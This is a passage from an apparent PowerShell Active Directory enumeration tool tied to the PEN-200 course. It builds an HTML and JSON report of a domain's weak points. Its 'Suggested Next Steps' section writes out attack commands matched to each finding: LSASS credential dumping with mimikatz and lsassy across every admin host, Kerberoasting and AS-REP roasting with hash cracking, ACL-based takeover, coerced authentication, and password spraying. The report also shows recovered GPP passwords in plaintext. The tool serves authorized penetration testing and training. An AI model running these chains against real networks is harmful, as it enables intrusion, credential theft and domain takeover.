    $headline = "Kerberoastable service account(s) found: $((($kerberoastable | Select-Object -First 3).Username) -join ', ')"
    $headlineSev = 'HIGH'
} elseif ($asrepRoastable.Count -gt 0) {
    $headline = "AS-REP roastable user(s) found: $((($asrepRoastable | Select-Object -First 3).Username) -join ', ')"
    $headlineSev = 'HIGH'
} else {
    $headline = "No immediate exploitation path surfaced - continue manual review of saved files."
    $headlineSev = 'INFO'
}

# Suggested attack chain - per finding type
$nextSteps = @()
if ($adminBoxes.Count -gt 0) {
    $nextSteps += @{
        Why = "Local admin on $($adminBoxes.Count) host(s)"
        Tools = @(
            "RDP in:  xfreerdp /u:$env:USERNAME /d:$($Script:Domain.Name) /v:<host>",
            "PsExec:  PsExec.exe \\<host> -s cmd.exe",
            "Dump LSASS for cached creds (one host):  procdump -ma lsass.exe lsass.dmp  then mimikatz.exe ""sekurlsa::minidump lsass.dmp""",
            "secretsdump (Kali, one host):  impacket-secretsdump <user>@<host>",
            "Dump LSASS on ALL $($adminBoxes.Count) admin host(s) in ONE pass (Kali, needs netexec+lsassy): nxc smb $($adminBoxes -join ',') -u $env:USERNAME -p '<password>' -M lsassy"
        )
    }
}
if ($kerberoastable.Count -gt 0) {
    $list = ($kerberoastable.Username -join ',')
    $nextSteps += @{
        Why = "$($kerberoastable.Count) Kerberoastable service account(s)"
        Tools = @(
            "Windows (Rubeus):  Rubeus.exe kerberoast /user:$($kerberoastable[0].Username) /outfile:hashes.txt",
            "Kali (Impacket):   impacket-GetUserSPNs $($Script:Domain.Name)/${env:USERNAME}:'<pass>' -dc-ip <DC> -request",
            "Crack:             hashcat -m 13100 hashes.txt rockyou.txt"
        )
    }
}
if ($asrepRoastable.Count -gt 0) {
    $list = ($asrepRoastable.Username -join ',')
    $nextSteps += @{
        Why = "$($asrepRoastable.Count) AS-REP roastable user(s) (no pre-auth required)"
        Tools = @(
            "Windows (Rubeus):  Rubeus.exe asreproast /user:$($asrepRoastable[0].Username) /format:hashcat /outfile:asrep.txt",
            "Kali (Impacket):   impacket-GetNPUsers $($Script:Domain.Name)/ -usersfile users.txt -no-pass -dc-ip <DC>",
            "Crack:             hashcat -m 18200 asrep.txt rockyou.txt"
        )
    }
}
if ($unexpectedHits.Count -gt 0) {
    $tipsByRight = @()
    foreach ($h in ($unexpectedHits | Group-Object Rights | Select-Object -First 5)) {
        $r = $h.Name; $target = $h.Group[0].TargetName
        if     ($r -match 'GenericAll|WriteDacl|WriteOwner') { $tipsByRight += "$r on $target  -> full takeover (reset password / change ACL / change owner)" }
        elseif ($r -match 'GenericWrite|WriteProperty')      { $tipsByRight += "$r on $target  -> if computer: RBCD attack (Set msDS-AllowedToActOnBehalfOfOtherIdentity); if user: set SPN + kerberoast / logon script" }
        elseif ($r -match 'ForceChangePassword')             { $tipsByRight += "ForceChangePassword on $target  -> Set-DomainUserPassword -Identity $target -AccountPassword (...)" }
        elseif ($r -match 'AllExtendedRights')               { $tipsByRight += "AllExtendedRights on $target  -> includes password reset + DCSync if on domain root" }
        elseif ($r -match 'Self')                            { $tipsByRight += "Self on $target  -> if group: net group <group> $env:USERNAME /add /domain" }
    }
    $nextSteps += @{ Why = "$($unexpectedHits.Count) suspicious ACE(s)"; Tools = $tipsByRight }
}
if ($unconstrainedComp.Count -gt 0 -or $unconstrainedUser.Count -gt 0) {
    $nextSteps += @{
        Why = "Unconstrained delegation found"
        Tools = @(
            "Compromise the box, then trigger a DA logon (printerbug / PetitPotam)",
            "Capture TGTs from memory:  Rubeus.exe monitor /interval:5"
        )
    }
}
if ($gppFindings.Count -gt 0) {
    $nextSteps += @{
        Why = "Cleartext password(s) in SYSVOL GPP cpassword"
        Tools = @("Try recovered password against all enabled accounts:  crackmapexec smb <subnet> -u users.txt -p '<password>'")
    }
}

# Cards data for "Attack surface" section
$cards = @()
$cards += @{ K='Kerberoastable users';  V=$kerberoastable.Username; Sev=if($kerberoastable.Count){'HIGH'}else{'OK'} }
$cards += @{ K='AS-REP roastable';      V=$asrepRoastable.Username; Sev=if($asrepRoastable.Count){'CRIT'}else{'OK'} }
$cards += @{ K='Unconstrained deleg.';  V=@($unconstrainedComp.HostName + $unconstrainedUser.Username); Sev=if($unconstrainedComp.Count+$unconstrainedUser.Count){'CRIT'}else{'OK'} }
$cards += @{ K='PASSWD_NOTREQD users';  V=$passNotReqd.Username; Sev=if($passNotReqd.Count){'HIGH'}else{'OK'} }
$cards += @{ K='Local admin on';         V=$adminBoxes; Sev=if($adminBoxes.Count){'CRIT'}else{'OK'} }
$cards += @{ K='Unexpected ACEs';        V=@(($unexpectedHits | Select-Object -First 5 | ForEach-Object { "$($_.Rights) -> $($_.TargetName)" })); Sev=if($unexpectedHits.Count){'CRIT'}else{'OK'} }
$cards += @{ K='GPP cpasswords';         V=$gppFindings.Plaintext; Sev=if($gppFindings.Count){'CRIT'}else{'OK'} }
$cards += @{ K='Shares (non-default)';   V=@($shareList | Where-Object { $_.Readable -and $_.Share -notin @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$') } | ForEach-Object UNC); Sev='INFO' }

# ----- Build HTML in a StringBuilder for clarity -----
$sb = New-Object System.Text.StringBuilder
[void]$sb.AppendLine(@"
<!DOCTYPE html><html><head><meta charset='utf-8'>
<title>AD Enum - $(HtmlEnc $Script:Domain.Name) - $(Get-Date -f yyyy-MM-dd)</title>
<style>
*{box-sizing:border-box;}
body{font-family:'Segoe UI',Roboto,sans-serif;background:#0a0a0a;color:#d4d4d4;padding:0;margin:0;line-height:1.4;}
.container{max-width:1280px;margin:0 auto;padding:24px;}
h1{color:#4ec9b0;font-size:24px;margin:0 0 6px;font-weight:600;}
h2{color:#9cdcfe;font-size:18px;margin:32px 0 12px;padding-bottom:6px;border-bottom:1px solid #2a2a2a;font-weight:600;}
h3{color:#dcdcaa;font-size:14px;margin:14px 0 8px;font-weight:600;text-transform:uppercase;letter-spacing:.5px;}
code,.mono{font-family:Consolas,'Courier New',monospace;background:#1a1a1a;padding:1px 6px;border-radius:3px;color:#ce9178;font-size:13px;}
.headline{padding:18px 22px;border-radius:6px;margin:14px 0 28px;font-size:15px;}
.headline.crit{background:#3a0a0a;border-left:6px solid #f44747;}
.headline.high{background:#2a0a2a;border-left:6px solid #c586c0;}
.headline.info{background:#0a1f2a;border-left:6px solid #569cd6;}
.headline-label{display:inline-block;font-size:11px;font-weight:700;background:#000;padding:3px 9px;border-radius:3px;margin-right:10px;vertical-align:middle;}
.crit{color:#f44747;}.high{color:#c586c0;}.med{color:#dcdcaa;}.ok{color:#6a9955;}.info{color:#569cd6;}
.meta{color:#888;font-size:13px;}
.identity-box{background:#141414;border-radius:6px;padding:16px 20px;border-left:4px solid #4ec9b0;margin-bottom:8px;}
.identity-box div{margin:4px 0;}
.identity-box .lbl{display:inline-block;width:170px;color:#888;font-size:12px;text-transform:uppercase;letter-spacing:.4px;}
.cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(280px,1fr));gap:12px;margin:12px 0;}
.card{background:#141414;border-radius:6px;padding:12px 16px;border-left:4px solid #444;}
.card.sev-CRIT{border-left-color:#f44747;}
.card.sev-HIGH{border-left-color:#c586c0;}
.card.sev-MED{border-left-color:#dcdcaa;}
.card.sev-OK{border-left-color:#6a9955;opacity:.55;}
.card.sev-INFO{border-left-color:#569cd6;}
.card .ck{font-size:11px;color:#888;text-transform:uppercase;letter-spacing:.5px;font-weight:600;}
.card .cv{margin-top:6px;color:#d4d4d4;font-size:13px;word-break:break-all;}
.card .cv ul{margin:4px 0;padding-left:18px;}
.card .cv li{margin:2px 0;}
.card .cv .empty{color:#555;font-style:italic;}
table{border-collapse:collapse;width:100%;margin:8px 0;font-size:13px;}
th,td{padding:7px 10px;text-align:left;border-bottom:1px solid #222;}
th{background:#1a1a1a;color:#9cdcfe;font-weight:600;font-size:12px;text-transform:uppercase;letter-spacing:.3px;}
tr:hover td{background:#181818;}
.sev-badge{display:inline-block;font-size:10px;font-weight:700;padding:3px 8px;border-radius:3px;color:#fff;text-transform:uppercase;letter-spacing:.4px;}
.sev-badge.CRIT{background:#a1260d;}
.sev-badge.HIGH{background:#6a1f8a;}
.sev-badge.MED {background:#9b7c0c;}
.sev-badge.OK  {background:#3a6a1f;}
.sev-badge.INFO{background:#1a4a6e;}
.fnd-row td:first-child{width:80px;}
details{background:#141414;border-radius:6px;padding:8px 14px;margin:8px 0;border:1px solid #222;}
details summary{cursor:pointer;color:#9cdcfe;font-weight:600;font-size:14px;outline:none;}
details summary::marker{color:#666;}
details[open]{padding-bottom:14px;}
.next-steps{background:#141414;border-radius:6px;padding:14px 18px;margin:8px 0;border-left:4px solid #dcdcaa;}
.next-steps .ns-why{color:#dcdcaa;font-weight:600;margin-bottom:6px;font-size:14px;}
.next-steps ul{margin:4px 0 0;padding-left:22px;}
.next-steps li{margin:4px 0;color:#d4d4d4;font-size:13px;font-family:Consolas,monospace;}
.stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:8px;margin:8px 0;}
.stat{background:#141414;padding:10px 14px;border-radius:4px;text-align:center;}
.stat .n{font-size:22px;color:#4ec9b0;font-weight:600;}
.stat .l{font-size:11px;color:#888;text-transform:uppercase;letter-spacing:.4px;margin-top:2px;}
.dim{color:#666;}
.fl{font-size:12px;color:#888;}
a{color:#569cd6;text-decoration:none;}a:hover{text-decoration:underline;}
.copy-target{cursor:pointer;}
.copy-target:hover{background:#252525;}
</style>
<script>
function cp(el){navigator.clipboard.writeText(el.innerText).then(()=>{el.style.background='#3a6a1f';setTimeout(()=>el.style.background='',600);});}
</script>
</head><body><div class='container'>
"@)

# ----- HEADER -----
[void]$sb.AppendLine("<h1>Active Directory Enumeration Report</h1>")
[void]$sb.AppendLine("<div class='meta'>$(HtmlEnc $Script:Domain.Name) &middot; from <span class='mono'>$(HtmlEnc $env:COMPUTERNAME)</span> &middot; $(Get-Date -f 'yyyy-MM-dd HH:mm')</div>")

# ----- HEADLINE -----
$hClass = $headlineSev.ToLower()
[void]$sb.AppendLine("<div class='headline $hClass'><span class='headline-label'>$headlineSev</span>$(HtmlEnc $headline)</div>")

# ----- SECTION 1: YOU ARE -----
[void]$sb.AppendLine("<h2>1 &middot; You Are</h2>")
[void]$sb.AppendLine("<div class='identity-box'>")
$directNames = ($myDirectGroups.Name | Sort-Object) -join ', '
if (-not $directNames) { $directNames = "<span class='dim'>(only default groups: Domain Users)</span>" } else { $directNames = HtmlEnc $directNames }
$indirectNames = ($myIndirectGroups.Name | Sort-Object) -join ', '
if (-not $indirectNames) { $indirectNames = "<span class='dim'>(none)</span>" } else { $indirectNames = HtmlEnc $indirectNames }
[void]$sb.AppendLine("<div><span class='lbl'>User</span> <span class='mono copy-target' onclick='cp(this)'>$(HtmlEnc ("$env:USERDOMAIN\$env:USERNAME"))</span></div>")
[void]$sb.AppendLine("<div><span class='lbl'>Distinguished Name</span> <span class='mono'>$(HtmlEnc $me.DN)</span></div>")
[void]$sb.AppendLine("<div><span class='lbl'>SID</span> <span class='mono'>$(HtmlEnc $me.SID)</span></div>")
[void]$sb.AppendLine("<div><span class='lbl'>AdminCount</span> $($me.AdminCount)$(if($me.AdminCount){' <span class=high>(privileged)</span>'})</div>")
[void]$sb.AppendLine("<div><span class='lbl'>Direct groups</span> $directNames</div>")
[void]$sb.AppendLine("<div><span class='lbl'>Indirect (via nesting)</span> $indirectNames$(if($myIndirectGroups.Count){' <span class=high>('+$myIndirectGroups.Count+' inherited)</span>'})</div>")
[void]$sb.AppendLine("<div><span class='lbl'>Last logon</span> $($me.LastLogonTime)</div>")
[void]$sb.AppendLine("<div><span class='lbl'>Password last set</span> $($me.PwdLastSet)</div>")
$accessLine = @()
if ($adminBoxes.Count) { $accessLine += "<span class='crit'>Local admin on $($adminBoxes.Count) host(s)</span>" }
if ($unexpectedHits.Count) { $accessLine += "<span class='crit'>$($unexpectedHits.Count) suspicious ACE(s)</span>" }
$readableNonDefault = @($shareList | Where-Object { $_.Readable -and $_.Share -notin @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$') })
if ($readableNonDefault.Count) { $accessLine += "$($readableNonDefault.Count) non-default readable share(s)" }
if (-not $accessLine) { $accessLine = @("<span class='dim'>no elevated access detected</span>") }
[void]$sb.AppendLine("<div style='margin-top:10px;border-top:1px solid #2a2a2a;padding-top:10px;'><span class='lbl'>Effective access</span> $($accessLine -join ' &middot; ')</div>")
[void]$sb.AppendLine("</div>")

# ----- SECTION 2: ATTACK SURFACE CARDS -----
[void]$sb.AppendLine("<h2>2 &middot; Attack Surface From Your User</h2>")
[void]$sb.AppendLine("<div class='cards'>")
foreach ($c in $cards) {
    $vals = @($c.V | Where-Object { $_ })
    $body = if ($vals.Count -eq 0) {
        "<span class='empty'>none</span>"
    } else {
        "<ul>" + ((@($vals) | Select-Object -First 8 | ForEach-Object { "<li>$(HtmlEnc $_)</li>" }) -join "") + $(if ($vals.Count -gt 8) { "<li>... +$($vals.Count - 8) more</li>" }) + "</ul>"
    }
    [void]$sb.AppendLine("<div class='card sev-$($c.Sev)'><div class='ck'>$(HtmlEnc $c.K) <span class='sev-badge $($c.Sev)'>$($c.Sev)</span></div><div class='cv'>$body</div></div>")
}
[void]$sb.AppendLine("</div>")

# ----- SECTION 3: SUGGESTED NEXT STEPS -----
if ($nextSteps.Count -gt 0) {
    [void]$sb.AppendLine("<h2>3 &middot; Suggested Next Steps</h2>")
    foreach ($ns in $nextSteps) {
        [void]$sb.AppendLine("<div class='next-steps'><div class='ns-why'>&rArr; $(HtmlEnc $ns.Why)</div><ul>")
        foreach ($t in $ns.Tools) { [void]$sb.AppendLine("<li>$(HtmlEnc $t)</li>") }
        [void]$sb.AppendLine("</ul></div>")
    }
}

# ----- SECTION 4: DOMAIN MAP -----
[void]$sb.AppendLine("<h2>4 &middot; Domain Map</h2>")
[void]$sb.AppendLine("<div class='stats'>")
[void]$sb.AppendLine("<div class='stat'><div class='n'>$($users.Count)</div><div class='l'>Users</div></div>")
[void]$sb.AppendLine("<div class='stat'><div class='n'>$($groups.Count)</div><div class='l'>Groups</div></div>")
[void]$sb.AppendLine("<div class='stat'><div class='n'>$($computers.Count)</div><div class='l'>Computers</div></div>")
[void]$sb.AppendLine("<div class='stat'><div class='n'>$(@($dcs).Count)</div><div class='l'>DCs</div></div>")
[void]$sb.AppendLine("<div class='stat'><div class='n'>$($privUsers.Count)</div><div class='l'>Privileged</div></div>")
[void]$sb.AppendLine("<div class='stat'><div class='n'>$($Findings.Count)</div><div class='l'>Findings</div></div>")
[void]$sb.AppendLine("</div>")

[void]$sb.AppendLine("<h3>FSMO Roles</h3>")
[void]$sb.AppendLine("<table><tr><th>Role</th><th>Holder</th></tr>")
[void]$sb.AppendLine("<tr><td>PDC Emulator</td><td class='mono'>$(HtmlEnc $Script:Domain.PdcRoleOwner.Name)</td></tr>")
[void]$sb.AppendLine("<tr><td>RID Master</td><td class='mono'>$(HtmlEnc $Script:Domain.RidRoleOwner.Name)</td></tr>")
[void]$sb.AppendLine("<tr><td>Infrastructure Master</td><td class='mono'>$(HtmlEnc $Script:Domain.InfrastructureRoleOwner.Name)</td></tr>")
[void]$sb.AppendLine("<tr><td>Schema Master</td><td class='mono'>$(HtmlEnc $forestObj.SchemaRoleOwner.Name)</td></tr>")
[void]$sb.AppendLine("<tr><td>Domain Naming Master</td><td class='mono'>$(HtmlEnc $forestObj.NamingRoleOwner.Name)</td></tr>")
[void]$sb.AppendLine("</table>")

[void]$sb.AppendLine("<h3>Computers</h3>")
[void]$sb.AppendLine("<table><tr><th>Host</th><th>OS</th><th>Version</th><th>DC?</th><th>Local admin?</th><th>Last logon</th></tr>")
foreach ($c in ($computers | Where-Object { $_.HostName } | Sort-Object { -not $_.IsDomainController }, OS)) {
    $isAdmin = $adminBoxes -contains $c.HostName
    [void]$sb.AppendLine("<tr><td class='mono'>$(HtmlEnc $c.HostName)</td><td>$(HtmlEnc $c.OS)</td><td>$(HtmlEnc $c.OSVersion)</td><td>$(if($c.IsDomainController){'<span class=high>DC</span>'})</td><td>$(if($isAdmin){'<span class=sev-badge>ADMIN</span>'})</td><td class='fl'>$($c.LastLogon)</td></tr>")
}
[void]$sb.AppendLine("</table>")

# ----- SECTION 5: PEOPLE (privileged) -----
[void]$sb.AppendLine("<h2>5 &middot; Privileged Accounts</h2>")
[void]$sb.AppendLine("<table><tr><th>Username</th><th>Groups</th><th>Last logon</th><th>Password last set</th><th>SPN</th></tr>")
foreach ($p in $privUsers) {
    $g = Get-CnNames $p.MemberOf
    [void]$sb.AppendLine("<tr><td class='mono'><b>$(HtmlEnc $p.Username)</b></td><td>$(HtmlEnc $g)</td><td class='fl'>$($p.LastLogonTime)</td><td class='fl'>$($p.PwdLastSet)</td><td class='mono fl'>$(HtmlEnc $p.SPN)</td></tr>")
}
[void]$sb.AppendLine("</table>")

# ----- SECTION 6: HIGH-VALUE GROUPS (nested) -----
[void]$sb.AppendLine("<h2>6 &middot; High-Value Groups</h2>")
foreach ($hv in @('Domain Admins','Enterprise Admins','Schema Admins','Administrators','Account Operators','DnsAdmins','Backup Operators')) {
    $g = $groups | Where-Object { $_.Name -eq $hv } | Select-Object -First 1
    if (-not $g) { continue }
    $members = Resolve-GroupMembersRecursive $g.DN
    if ($members.Count -eq 0) {
        [void]$sb.AppendLine("<details><summary>$(HtmlEnc $hv) <span class='dim'>(empty)</span></summary></details>")
    } else {
        [void]$sb.AppendLine("<details><summary>$(HtmlEnc $hv) <span class='dim'>($($g.MemberCount) direct member(s))</span></summary>")
        [void]$sb.AppendLine("<pre class='mono' style='background:#0a0a0a;padding:8px;border-radius:4px;margin:6px 0;font-size:12px;'>")
        foreach ($m in $members) { [void]$sb.AppendLine((HtmlEnc $m)) }
        [void]$sb.AppendLine("</pre></details>")
    }
}

# ----- SECTION 6b: NESTED GROUPS (custom / department-style) -----
if ($nestedGroups.Count -gt 0) {
    [void]$sb.AppendLine("<h2>6b &middot; Nested Custom Groups (group-in-group chains)</h2>")
    [void]$sb.AppendLine("<p class='meta'>Groups that contain other groups as members. Effective permissions flow upward: members of a nested child group inherit the parent group's rights. Re-enumerate from each effective member.</p>")
    foreach ($g in $nestedGroups) {
        $members = Resolve-GroupMembersRecursive $g.DN
        [void]$sb.AppendLine("<details open><summary>$(HtmlEnc $g.Name) <span class='dim'>($($g.MemberCount) direct, $(($members | Where-Object { $_ -match '^\[USER ' }).Count) effective users)</span></summary>")
        [void]$sb.AppendLine("<pre class='mono' style='background:#0a0a0a;padding:8px;border-radius:4px;margin:6px 0;font-size:12px;'>")
        foreach ($m in $members) {
            $line = HtmlEnc $m
            # Highlight nested groups
            if ($m -match '\[GROUP\]') { $line = "<span class='high'>$line</span>" }
            elseif ($m -match '\[USER ') { $line = "<span class='ok'>$line</span>" }
            [void]$sb.AppendLine($line)
        }
        [void]$sb.AppendLine("</pre></details>")
    }
}

# ----- SECTION 7: ALL FINDINGS TABLE (collapsible) -----
[void]$sb.AppendLine("<h2>7 &middot; All Findings</h2>")
[void]$sb.AppendLine("<details open><summary>$($Findings.Count) finding(s) total - click to collapse</summary>")
[void]$sb.AppendLine("<table><tr><th>Sev</th><th>Detail</th></tr>")
foreach ($f in ($Findings | Sort-Object @{e='Severity';desc=$true})) {
    [void]$sb.AppendLine("<tr class='fnd-row'><td><span class='sev-badge $($f.Severity)'>$($f.Severity)</span></td><td>$(HtmlEnc $f.Finding)</td></tr>")
}
[void]$sb.AppendLine("</table></details>")

# ----- SECTION 8: DETAILED EVIDENCE (collapsible per category) -----
[void]$sb.AppendLine("<h2>8 &middot; Detailed Evidence</h2>")

if ($kerberoastable.Count) {
    [void]$sb.AppendLine("<details><summary>Kerberoastable users ($($kerberoastable.Count))</summary><table><tr><th>User</th><th>SPN(s)</th><th>Pwd last set</th></tr>")
    foreach ($k in $kerberoastable) { [void]$sb.AppendLine("<tr><td class='mono'>$(HtmlEnc $k.Username)</td><td class='mono'>$(HtmlEnc $k.SPN)</td><td class='fl'>$($k.PwdLastSet)</td></tr>") }
    [void]$sb.AppendLine("</table></details>")
}

if ($asrepRoastable.Count) {
    [void]$sb.AppendLine("<details><summary>AS-REP roastable users ($($asrepRoastable.Count))</summary><table><tr><th>User</th><th>Enabled</th><th>Pwd last set</th></tr>")
    foreach ($a in $asrepRoastable) { [void]$sb.AppendLine("<tr><td class='mono'>$(HtmlEnc $a.Username)</td><td>$($a.Enabled)</td><td class='fl'>$($a.PwdLastSet)</td></tr>") }
    [void]$sb.AppendLine("</table></details>")
}

if ($unexpectedHits.Count) {
    [void]$sb.AppendLine("<details open><summary>Unexpected ACEs - non-default principals holding powerful rights ($($unexpectedHits.Count))</summary>")
    [void]$sb.AppendLine("<table><tr><th>Target</th><th>Identity</th><th>Rights</th><th>Inherited</th></tr>")
    foreach ($h in $unexpectedHits) { [void]$sb.AppendLine("<tr><td class='mono'>$(HtmlEnc $h.TargetName)</td><td class='mono'>$(HtmlEnc $h.Identity)</td><td><span class='crit'><b>$(HtmlEnc $h.Rights)</b></span></td><td>$($h.Inherited)</td></tr>") }
    [void]$sb.AppendLine("</table></details>")
}

if ($gppFindings.Count) {
    [void]$sb.AppendLine("<details open><summary>GPP cpassword findings ($($gppFindings.Count))</summary><table><tr><th>File</th><th>User</th><th>Plaintext</th></tr>")
    foreach ($g in $gppFindings) { [void]$sb.AppendLine("<tr><td class='fl'>$(HtmlEnc $g.File)</td><td class='mono'>$(HtmlEnc $g.UserName)</td><td class='mono crit'><b>$(HtmlEnc $g.Plaintext)</b></td></tr>") }
    [void]$sb.AppendLine("</table></details>")
}

if ($allSessions.Count) {
    [void]$sb.AppendLine("<details><summary>Sessions captured ($($allSessions.Count))</summary><table><tr><th>Server</th><th>User</th><th>Client</th></tr>")
    foreach ($s in $allSessions) {
        $isPriv = ($privUsers.Username -contains $s.User)
        [void]$sb.AppendLine("<tr><td class='mono'>$(HtmlEnc $s.Server)</td><td class='mono'>$(if($isPriv){"<b class='crit'>$(HtmlEnc $s.User)</b>"}else{HtmlEnc $s.User})</td><td class='fl'>$(HtmlEnc $s.Client)</td></tr>")
    }
    [void]$sb.AppendLine("</table></details>")
}

if ($shareList.Count) {
    [void]$sb.AppendLine("<details><summary>Shares discovered ($($shareList.Count))</summary><table><tr><th>Host</th><th>Share</th><th>Readable?</th></tr>")
    foreach ($s in $shareList) {
        $isDefault = $s.Share -in @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$')
        $row = "<tr><td class='mono'>$(HtmlEnc $s.Host)</td><td class='mono'>$(HtmlEnc $s.Share)$(if(-not $isDefault){' <span class=med>(custom)</span>'})</td><td>$(if($s.Readable){'<span class=ok>YES</span>'}else{'<span class=dim>no</span>'})</td></tr>"
        [void]$sb.AppendLine($row)
    }
    [void]$sb.AppendLine("</table></details>")
}

if ($kwFindings.Count) {
    [void]$sb.AppendLine("<details><summary>Share keyword hits ($($kwFindings.Count))</summary><table><tr><th>File</th><th>Snippets</th></tr>")
    foreach ($k in $kwFindings) { [void]$sb.AppendLine("<tr><td class='fl mono'>$(HtmlEnc $k.File)</td><td class='fl'>$(HtmlEnc $k.Snippets)</td></tr>") }
    [void]$sb.AppendLine("</table></details>")
}

if ($uacHits.Count) {
    [void]$sb.AppendLine("<details><summary>UAC flag findings ($($uacHits.Count))</summary><table><tr><th>Object</th><th>Flag</th></tr>")
    foreach ($u in $uacHits) {
        $parts = $u -split ': ', 2
        [void]$sb.AppendLine("<tr><td class='mono'>$(HtmlEnc $parts[0])</td><td>$(HtmlEnc $parts[1])</td></tr>")
    }
    [void]$sb.AppendLine("</table></details>")
}

# ----- FILES -----
[void]$sb.AppendLine("<h2>9 &middot; Raw Output Files</h2>")
[void]$sb.AppendLine("<details><summary>$((Get-ChildItem $OutputPath -File).Count) file(s)</summary><table><tr><th>Name</th><th>Size</th></tr>")
foreach ($f in (Get-ChildItem $OutputPath -File | Sort-Object Name)) {
    [void]$sb.AppendLine("<tr><td><a href='./$(HtmlEnc $f.Name)'>$(HtmlEnc $f.Name)</a></td><td class='fl'>$([math]::Round($f.Length/1KB,1)) KB</td></tr>")
}
[void]$sb.AppendLine("</table></details>")

[void]$sb.AppendLine("<div class='meta' style='margin-top:30px;text-align:center;padding:18px;border-top:1px solid #222;'>Generated by Invoke-ADEnum.ps1 &middot; PEN-200 Ch.22 methodology</div>")
[void]$sb.AppendLine("</div></body></html>")

$sb.ToString() | Out-File (Join-Path $OutputPath 'report.html') -Encoding UTF8
Write-Good "HTML report: $(Join-Path $OutputPath 'report.html')"
Write-Good "Open it with:  start $(Join-Path $OutputPath 'report.html')"

# ============================================================================
# STRUCTURED findings.json  --  fuel for downstream tools (adplan, adkit)
# Stable schema, machine-readable, contains every actionable datapoint.
# ============================================================================
Write-Banner "STRUCTURED OUTPUT (findings.json)"

# Resolve DC IPs once for export
$dcExport = @()
foreach ($d in $dcs) {
    try { $ip = ([System.Net.Dns]::GetHostAddresses($d.HostName) | Where-Object AddressFamily -eq 'InterNetwork')[0].IPAddressToString } catch { $ip = $null }
    $dcExport += [pscustomobject]@{ hostname = $d.HostName; ip = $ip }
}

# Domain policy from net accounts /domain
$policyMap = @{}
try {
    $netOut = & net.exe accounts /domain 2>&1 | Out-String
    if ($netOut -match 'Lockout threshold:\s*(\S+)')               { $policyMap.lockout_threshold = $Matches[1] }
    if ($netOut -match 'Lockout duration \(minutes\):\s*(\d+)')   { $policyMap.lockout_duration_min = [int]$Matches[1] }
    if ($netOut -match 'Lockout observation window \(minutes\):\s*(\d+)') { $policyMap.lockout_window_min = [int]$Matches[1] }
    if ($netOut -match 'Minimum password length:\s*(\d+)')        { $policyMap.min_password_length = [int]$Matches[1] }
    if ($netOut -match 'Maximum password age \(days\):\s*(\d+)')  { $policyMap.max_password_age_days = [int]$Matches[1] }
} catch {}

# Kerberoastable users with structured fields
$kerbExport = foreach ($u in $kerberoastable) {
    [pscustomobject]@{
        username     = $u.Username
        spn          = $u.SPN
        pwd_last_set = if ($u.PwdLastSet) { $u.PwdLastSet.ToString('o') } else { $null }
        admin_count  = $u.AdminCount
    }
}

# AS-REP roastable users
$asrepExport = foreach ($u in $asrepRoastable) {
    [pscustomobject]@{
        username     = $u.Username
        enabled      = $u.Enabled
        pwd_last_set = if ($u.PwdLastSet) { $u.PwdLastSet.ToString('o') } else { $null }
        admin_count  = $u.AdminCount
    }
}

# UAC-flag users
$passwdNotReqdExport = foreach ($u in $passNotReqd) {
    [pscustomobject]@{ username = $u.Username; enabled = $u.Enabled }
}
$unconstrainedUserExport = foreach ($u in $unconstrainedUser) {
    [pscustomobject]@{ username = $u.Username; enabled = $u.Enabled }
}
$unconstrainedCompExport = foreach ($c in $unconstrainedComp) {
    [pscustomobject]@{ hostname = $c.HostName; sam = $c.SAM; os = $c.OS }
}

# Privileged users (admin_count=1 OR direct/indirect HV membership)
$privExport = foreach ($p in $privUsers) {
    [pscustomobject]@{
        username      = $p.Username
        admin_count   = $p.AdminCount
        groups        = (Get-CnNames $p.MemberOf) -split ', ' | Where-Object { $_ }
        pwd_last_set  = if ($p.PwdLastSet) { $p.PwdLastSet.ToString('o') } else { $null }
        last_logon    = if ($p.LastLogonTime) { $p.LastLogonTime.ToString('o') } else { $null }
        spn           = $p.SPN
    }
}

# All users (compact)
$allUsersExport = foreach ($u in $users) {
    [pscustomobject]@{
        username     = $u.Username
        enabled      = $u.Enabled
        admin_count  = $u.AdminCount
        dn           = $u.DN
        sid          = $u.SID
        spn          = $u.SPN
        uac_raw      = $u.UAC_Raw
    }
}

# Computers
$compExport = foreach ($c in ($computers | Where-Object { $_.HostName })) {
    [pscustomobject]@{
        hostname     = $c.HostName
        sam          = $c.SAM
        os           = $c.OS
        os_version   = $c.OSVersion
        is_dc        = $c.IsDomainController
        dn           = $c.DN
        sid          = $c.SID
        is_local_admin = ($adminBoxes -contains $c.HostName)
    }
}

# ACE findings (unexpected)
$aceExport = foreach ($h in $unexpectedHits) {
    [pscustomobject]@{
        target_name = $h.TargetName
        target_dn   = $h.TargetDN
        identity    = $h.Identity
        rights      = "$($h.Rights)"
        inherited   = [bool]$h.Inherited
        # heuristic: target type from DN
        target_type = if ($h.TargetDN -match ',CN=Computers,|,OU=Domain Controllers,') { 'computer' }
                      elseif ($h.TargetDN -match ',CN=Users,') {
                          if ($groups | Where-Object DN -eq $h.TargetDN) { 'group' } else { 'user' }
                      } else { 'object' }
    }
}

# Sessions
$sessionsExport = foreach ($s in $allSessions) {
    $isPrivSession = ($privUsers.Username -contains $s.User)
    [pscustomobject]@{
        server    = $s.Server
        user      = $s.User
        client    = $s.Client
        is_priv_user = $isPrivSession
    }
}

# Shares
$sharesExport = foreach ($s in $shareList) {
    [pscustomobject]@{
        host       = $s.Host
        share      = $s.Share
        unc        = $s.UNC
        readable   = $s.Readable
        is_default = ($s.Share -in @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$'))
    }
}

# High-value group memberships (with nested resolution)
$hvMembership = @{}
foreach ($hv in $hvGroupNames) {
    $g = $groups | Where-Object { $_.Name -eq $hv } | Select-Object -First 1
    if (-not $g) { continue }
    $members = Resolve-GroupMembersRecursive $g.DN
    $userMembers = $members | Where-Object { $_ -match '\[USER \] (\S+)' } | ForEach-Object {
        if ($_ -match '\[USER \] (\S+)') { $Matches[1] }
    } | Sort-Object -Unique
    $hvMembership[$hv] = @{
        direct_count    = $g.MemberCount
        effective_users = @($userMembers)
    }
}

# Effective groups (current user)
$myEffectiveExport = @{
    direct_groups   = @($myDirectGroups.Name)
    indirect_groups = @($myIndirectGroups.Name)
}

# Determine if current user is effectively privileged
